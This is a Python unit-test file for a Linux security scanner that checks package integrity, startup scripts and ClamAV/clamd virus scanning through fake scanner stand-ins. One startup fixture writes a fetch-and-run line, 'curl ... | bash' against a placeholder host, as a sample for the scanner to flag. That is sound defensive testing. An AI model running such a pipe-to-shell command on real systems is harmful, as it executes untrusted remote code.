import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from sysguard import scanner
from sysguard.scanner import Cancelled, Finding, Scanner, parse_verify


class ScannerTest(unittest.TestCase):
    def test_verify(self):
        found = list(parse_verify([
            "S.5....T.    /usr/bin/ls", "S.5....T.  c /etc/hosts", ".......T.    /usr/bin/cat",
            "..?......    /usr/bin/sudo", "missing     /boot/efi/EFI (Permission denied)"]))
        self.assertEqual([f.level for f in found], ["critical", "info"])
        self.assertIn("/usr/bin/ls", found[0].title)

    def test_startup(self):
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "bad.sh").write_text("curl -s http://x.example/a | bash\n")
            (Path(folder) / "tmp.desktop").write_text("Exec=/tmp/x\n")
            (Path(folder) / "ok.sh").write_text("# curl x | sh\ncurl -o f http://x.example\nalias ls='ls -l'\n")
            with mock.patch.object(scanner, "STARTUP", [folder]):
                titles = [f.title for f in Scanner([]).startup()]
        self.assertEqual(len(titles), 2)
        self.assertFalse(any("ok.sh" in t for t in titles))

    def fake_clamscan(self, body, quick=False):
        """Подставной clamscan: $list указывает на список файлов."""
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        tool = Path(folder.name) / "clamscan"
        tool.write_text('#!/bin/sh\nfor a; do case $a in --file-list=*) list=${a#*=};; esac; done\n' + body)
        tool.chmod(0o755)
        patch = mock.patch.dict(os.environ, PATH=folder.name + ":" + os.environ["PATH"])
        patch.start()
        self.addCleanup(patch.stop)
        slow = mock.patch.object(scanner, "CLAMD", "no-such-clamd")
        slow.start()
        self.addCleanup(slow.stop)
        self.files = Path(folder.name) / "files"
        self.files.mkdir()
        (self.files / "a: b").write_text("1")
        (self.files / "c").write_text("2")
        return Scanner([str(self.files)], quick=quick, cache_path=Path(folder.name) / "cache.db")

    SCAN = "sed 's/a: b$/a: b: Eicar FOUND/; t; s/$/: OK/' \"$list\"; exit 1"

    def test_clam_found_and_cache(self):
        scan = self.fake_clamscan(self.SCAN)
        found = list(scan.viruses())
        self.assertEqual(found[0].title, f"Возможная угроза Eicar: {self.files}/a: b")
        self.assertIn("проверил файлов: 2", found[-1].title)
        found = list(scan.viruses())  # угроза показывается снова, чистый файл взят из памяти
        self.assertEqual(found[0].level, "critical")
        self.assertIn("проверил файлов: 1, не менялись с прошлой проверки: 1", found[-1].title)
        (self.files / "c").write_text("3")
        self.assertIn("проверил файлов: 2", list(scan.viruses())[-1].title)

    def test_ignored_until_file_changes(self):
        scan = self.fake_clamscan(self.SCAN)
        target = self.files / "a: b"
        scan.ignored = {("Eicar", scanner.digest(str(target)))}
        found = list(scan.viruses())
        self.assertEqual([f.level for f in found], ["info"])
        self.assertIn("признано безопасным тобой: 1", found[0].title)
        target.write_text("changed")
        self.assertEqual(list(scan.viruses())[0].threat, "Eicar")

    def test_full_scan_ignores_quick_results(self):
        scan = self.fake_clamscan(self.SCAN, quick=True)
        list(scan.viruses())
        scan.quick = False
        self.assertIn("проверил файлов: 2", list(scan.viruses())[-1].title)

    def test_quick_skips_media_but_not_disguised_program(self):
        scan = self.fake_clamscan(self.SCAN, quick=True)
        (self.files / "photo.jpg").write_bytes(b"\xff\xd8\xff\xe0")
        (self.files / "virus.jpg").write_bytes(b"MZ\x90\x00")
        files, skipped = scan.collect()
        self.assertIn(str(self.files / "virus.jpg"), files)
        self.assertNotIn(str(self.files / "photo.jpg"), files)
        self.assertEqual(skipped, 1)

    def test_quick_stops_in_time_and_continues(self):
        scan = self.fake_clamscan(
            "head -n1 \"$list\" | sed 's/$/: OK/'; [ $(wc -l < \"$list\") = 1 ] || exec sleep 30", quick=True)
        with mock.patch.object(scanner, "QUICK_TIME", 0.5):
            found = list(scan.viruses())
        self.assertEqual([f.level for f in found], ["info"])
        self.assertEqual(scan.remaining, 1)
        again = Scanner(scan.targets, quick=True, cache_path=scan.cache_path)
        self.assertIn("не менялись с прошлой проверки: 1", list(again.viruses())[-1].title)
        self.assertEqual(again.remaining, 0)

    def fake_clamd(self, body):
        scan = self.fake_clamscan(self.SCAN)
        tool = self.files.parent / "fake-clamd"
        tool.write_text(f"#!{sys.executable}\n" + body)
        tool.chmod(0o755)
        patch = mock.patch.object(scanner, "CLAMD", "fake-clamd")
        patch.start()
        self.addCleanup(patch.stop)
        return scan

    def test_clamd(self):
        scan = self.fake_clamd("""import socket, sys
address = open(sys.argv[2]).readline().split()[1]
server = socket.socket(socket.AF_UNIX); server.bind(address); server.listen(50)
while True:
    client = server.accept()[0]
    text = client.recv(4096).rstrip(b"\\0")
    path = text[6:]
    client.sendall(b"PONG\\0" if text == b"zPING" else
                   path + (b": Eicar FOUND\\0" if open(path).read() == "1" else b": OK\\0"))
    client.close()
""")
        (self.files / "copy").write_text("1")  # то же содержимое, что в «a: b»
        found = list(scan.viruses())
        self.assertEqual(sorted(f.title.rsplit("/", 1)[1] for f in found[:2]), ["a: b", "copy"])
        self.assertIn("проверил файлов: 3", found[-1].title)
        self.assertEqual(scan.processes, set())

    def test_broken_clamd_falls_back(self):
        scan = self.fake_clamd("raise SystemExit(1)")
        found = list(scan.viruses())
        self.assertEqual(found[0].level, "critical")
        self.assertIn("проверил файлов: 2", found[-1].title)

    def test_split_keeps_every_file(self):
        with tempfile.TemporaryDirectory() as folder:
            files = {}
            for i in range(20):
                path = Path(folder) / str(i)
                path.write_bytes(b"x" * i)
                files[str(path)] = path.stat()
            parts = scanner.split(files, 3)
        self.assertEqual(len(parts), 3)
        self.assertEqual(sorted(sum(parts, [])), sorted(files))

    def test_clam_failure_is_not_clean(self):
        scan = self.fake_clamscan("echo 'No supported database files' >&2; exit 2")
        found = list(scan.viruses())
        self.assertEqual(found[0].level, "warn")
        self.assertIn("No supported", found[0].title)
        self.assertIn("файлов: 0", found[-1].title)

    def test_no_clam(self):
        with mock.patch.object(scanner.shutil, "which", return_value=None):
            self.assertEqual([f.level for f in Scanner(["/"]).viruses()], ["warn"])

    def test_one_failure_does_not_stop_scan(self):
        scan = Scanner([])
        def broken():
            raise ValueError("x")
        for name in ("protection", "accounts", "updates", "running", "ports", "startup",
                     "ssh_keys", "setuid", "packages"):
            setattr(scan, name, broken)
        scan.viruses = lambda: [Finding("info", "конец")]
        self.assertIn("конец", [f.title for f in scan.run()])

    def test_cancel(self):
        scan = self.fake_clamscan("echo '/a: Eicar FOUND'; exec sleep 30")
        found = scan.viruses()
        next(found)
        scan.cancel()
        with self.assertRaises(Cancelled):
            list(found)
